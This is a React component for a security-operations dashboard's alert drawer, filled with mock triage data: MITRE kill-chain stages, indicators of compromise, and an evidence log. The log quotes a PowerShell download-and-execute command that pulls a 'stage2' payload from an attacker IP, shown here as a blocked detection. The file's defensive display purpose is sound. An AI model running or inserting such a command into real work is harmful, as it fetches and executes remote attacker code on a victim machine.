"use client";

import { X, Shield, Clock, MapPin, User, Terminal, ExternalLink } from "lucide-react";
import { cn } from "@/lib/utils";
import { useEffect, useRef } from "react";
import { useFocusTrap } from "@/hooks/use-focus-trap";

interface Alert {
  id: string;
  sev: string;
  title: string;
  source: string;
  assignee: string;
  time: string;
  iocs: number;
}

type TriageColumn = "new" | "investigating" | "contained" | "resolved";

const COLUMN_OPTIONS: { value: TriageColumn; label: string }[] = [
  { value: "new",           label: "New" },
  { value: "investigating", label: "Investigating" },
  { value: "contained",     label: "Contained" },
  { value: "resolved",      label: "Resolved" },
];

const SEV_COLOR: Record<string, string> = {
  CRITICAL: "text-critical badge-critical",
  HIGH: "text-high badge-high",
  MEDIUM: "text-warning badge-medium",
  LOW: "text-safe badge-safe",
};

const KILL_CHAIN_STAGES = [
  { tactic: "Initial Access", technique: "T1566: Phishing", status: "confirmed" },
  { tactic: "Execution", technique: "T1059: Command & Script", status: "confirmed" },
  { tactic: "Persistence", technique: "T1053: Scheduled Task", status: "suspected" },
  { tactic: "Privilege Esc.", technique: "T1548: Abuse Elevation", status: "suspected" },
  { tactic: "Lateral Movement", technique: "T1021: Remote Services", status: "investigating" },
  { tactic: "Exfiltration", technique: "T1041: Exfil Over C2", status: "blocked" },
];

const STATUS_DOT: Record<string, string> = {
  confirmed: "bg-critical",
  suspected: "bg-warning",
  investigating: "bg-info",
  blocked: "bg-safe",
};

const IOCS = [
  { type: "IP", value: "198.51.100.34", geo: "RU" },
  { type: "Domain", value: "c2.darkside-svr.ru", geo: "RU" },
  { type: "Hash", value: "a3f2b8c1...9e4d", geo: "-" },
  { type: "IP", value: "203.0.113.222", geo: "UA" },
];

interface AlertDetailDrawerProps {
  alert: Alert | null;
  onClose: () => void;
  /** Optional: current column of the open alert. When provided alongside `onMove`, a keyboard-accessible status selector appears in the drawer footer — WCAG 2.2 SC 2.5.7 alternative to drag-and-drop. */
  currentColumn?: TriageColumn;
  onMove?: (to: TriageColumn) => void;
}

export function AlertDetailDrawer({ alert, onClose, currentColumn, onMove }: AlertDetailDrawerProps) {
  const panelRef = useRef<HTMLDivElement>(null);

  /* Shared focus-trap hook restores focus to the trigger on close — matches
     the pattern used by command-palette + sidebar + notification dropdown. */
  useFocusTrap(panelRef, alert !== null);

  useEffect(() => {
    if (!alert) return;
    panelRef.current?.focus();
  }, [alert]);

  if (!alert) return null;

  return (
    <>
      {/* Backdrop */}
      <div className="fixed inset-0 z-40 bg-background/60 backdrop-blur-sm" onClick={onClose} aria-hidden="true" />

      {/* Drawer panel — 70% width on desktop */}
      <div
        ref={panelRef}
        role="dialog"
        aria-modal="true"
        aria-label="Alert detail"
        tabIndex={-1}
        onKeyDown={(e) => {
          if (e.key === "Escape") onClose();
        }}
        className="fixed inset-y-0 right-0 z-50 flex w-full flex-col border-l border-border bg-card shadow-2xl shadow-black/40 md:w-[70%] lg:w-[60%]">
        {/* Header */}
        <div className="flex items-center justify-between border-b border-border px-5 py-4">
          <div className="flex items-center gap-3">
            <span className={cn("rounded px-2 py-0.5 text-[10px] font-bold uppercase", SEV_COLOR[alert.sev])}>
              {alert.sev}
            </span>
            <span className="font-mono text-sm text-muted-foreground">{alert.id}</span>
          </div>
          <button onClick={onClose} className="inline-flex h-9 w-9 items-center justify-center rounded-lg text-muted-foreground hover:bg-muted hover:text-foreground transition-colors" aria-label="Close drawer">
            <X className="h-4 w-4" />
          </button>
        </div>

        {/* Content — scrollable */}
        <div className="flex-1 overflow-y-auto">
          {/* Title + meta */}
          <div className="border-b border-border px-5 py-5">
            <h2 className="text-lg font-semibold text-foreground">{alert.title}</h2>
            <div className="mt-3 flex flex-wrap gap-4 text-xs text-muted-foreground">
              <span className="flex items-center gap-1.5"><Shield className="h-3 w-3" /> {alert.source}</span>
              <span className="flex items-center gap-1.5"><Clock className="h-3 w-3" /> {alert.time} ago</span>
              <span className="flex items-center gap-1.5"><User className="h-3 w-3" /> {alert.assignee === "-" ? "Unassigned" : alert.assignee}</span>
              <span className="flex items-center gap-1.5"><Terminal className="h-3 w-3" /> {alert.iocs} IOCs</span>
            </div>
          </div>

          {/* AI Triage Summary */}
          <div className="border-b border-border px-5 py-4">
            <div className="rounded-lg border border-info/20 bg-info/5 p-4">
              <p className="mb-1 text-[10px] font-semibold uppercase tracking-wider text-info">AI Triage Summary</p>
              <p className="text-sm leading-relaxed text-foreground">
                This alert matches <span className="font-mono font-semibold text-critical">T1566 (Phishing)</span> followed by lateral movement patterns. Similar activity was observed 3× in the last 7 days from the same source IP range. Confidence: <span className="font-semibold text-critical">High</span>. Recommend immediate isolation of affected endpoint.
              </p>
            </div>
          </div>

          {/* Kill Chain Timeline */}
          <div className="border-b border-border px-5 py-4">
            <h3 className="mb-3 text-xs font-semibold uppercase tracking-wider text-muted-foreground">Kill Chain Progress</h3>
            <div className="space-y-0">
              {KILL_CHAIN_STAGES.map((stage, i) => (
                <div key={stage.tactic} className="flex items-start gap-3 pb-3 last:pb-0">
                  <div className="flex flex-col items-center">
                    <div className={cn("h-2.5 w-2.5 rounded-full", STATUS_DOT[stage.status])} />
                    {i < KILL_CHAIN_STAGES.length - 1 && (
                      <div className="mt-1 h-6 w-px bg-border" />
                    )}
                  </div>
                  <div className="flex-1 -mt-0.5">
                    <p className="text-xs font-medium text-foreground">{stage.tactic}</p>
                    <p className="font-mono text-[11px] text-muted-foreground">{stage.technique}</p>
                  </div>
                  <span className={cn(
                    "mt-0.5 rounded px-1.5 py-0.5 text-[9px] font-semibold uppercase",
                    stage.status === "confirmed" ? "badge-critical" :
                    stage.status === "suspected" ? "badge-medium" :
                    stage.status === "investigating" ? "text-info bg-info/10 border border-info/20" :
                    "text-safe bg-safe/10 border border-safe/20"
                  )}>
                    {stage.status}
                  </span>
                </div>
              ))}
            </div>
          </div>

          {/* IOCs */}
          <div className="border-b border-border px-5 py-4">
            <h3 className="mb-3 text-xs font-semibold uppercase tracking-wider text-muted-foreground">Indicators of Compromise ({IOCS.length})</h3>
            <div className="space-y-1.5">
              {IOCS.map((ioc) => (
                <div key={ioc.value} className="flex items-center gap-3 rounded-md bg-muted/30 px-3 py-2 font-mono text-xs">
                  <span className="w-14 shrink-0 text-muted-foreground">{ioc.type}</span>
                  <span className="flex-1 truncate text-foreground">{ioc.value}</span>
                  <span className="flex items-center gap-1 text-muted-foreground">
                    <MapPin className="h-3 w-3" /> {ioc.geo}
                  </span>
                </div>
              ))}
            </div>
          </div>

          {/* Raw Log Snippet */}
          <div className="px-5 py-4">
            <h3 className="mb-3 text-xs font-semibold uppercase tracking-wider text-muted-foreground">Evidence</h3>
            <pre className="overflow-x-auto rounded-lg bg-background p-4 font-mono text-[11px] leading-relaxed text-muted-foreground">
{`[2026-04-10 09:14:22 UTC] EDR: Process injection detected
  PID: 4821 → svchost.exe → powershell.exe
  Cmdline: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.34/stage2')
  User: CORP\\finance-svc
  Endpoint: WIN-PROD-07 (10.0.1.47)
  Action: PROCESS_BLOCKED → ENDPOINT_ISOLATED`}</pre>
          </div>
        </div>

        {/* Footer actions */}
        <div className="flex flex-wrap items-center gap-2 border-t border-border px-5 py-3">
          {/* Keyboard-accessible alternative to drag-and-drop (WCAG 2.2 SC 2.5.7 Dragging Movements) */}
          {onMove && currentColumn && (
            <label className="flex items-center gap-2 text-xs text-muted-foreground">
              <span>Status</span>
              <select
                value={currentColumn}
                onChange={(e) => onMove(e.target.value as TriageColumn)}
                className="rounded-md border border-border bg-background px-2 py-1.5 text-xs font-medium text-foreground focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-[var(--ring)]"
                aria-label={`Move ${alert.id} to another status column`}
              >
                {COLUMN_OPTIONS.map((opt) => (
                  <option key={opt.value} value={opt.value}>{opt.label}</option>
                ))}
              </select>
            </label>
          )}
          <button className="flex items-center gap-1.5 rounded-lg bg-critical px-3 py-2 text-xs font-medium text-[var(--critical-foreground)] transition-colors hover:bg-critical/90">
            Escalate
          </button>
          <button className="flex items-center gap-1.5 rounded-lg border border-border px-3 py-2 text-xs font-medium text-foreground transition-colors hover:bg-muted">
            Assign to Analyst
          </button>
          <button className="flex items-center gap-1.5 rounded-lg border border-border px-3 py-2 text-xs font-medium text-foreground transition-colors hover:bg-muted">
            Run Playbook
          </button>
          <button className="ml-auto flex items-center gap-1 rounded-lg px-3 py-2 text-xs text-muted-foreground transition-colors hover:text-foreground">
            Full Report <ExternalLink className="h-3 w-3" aria-hidden="true" />
          </button>
        </div>
      </div>
    </>
  );
}
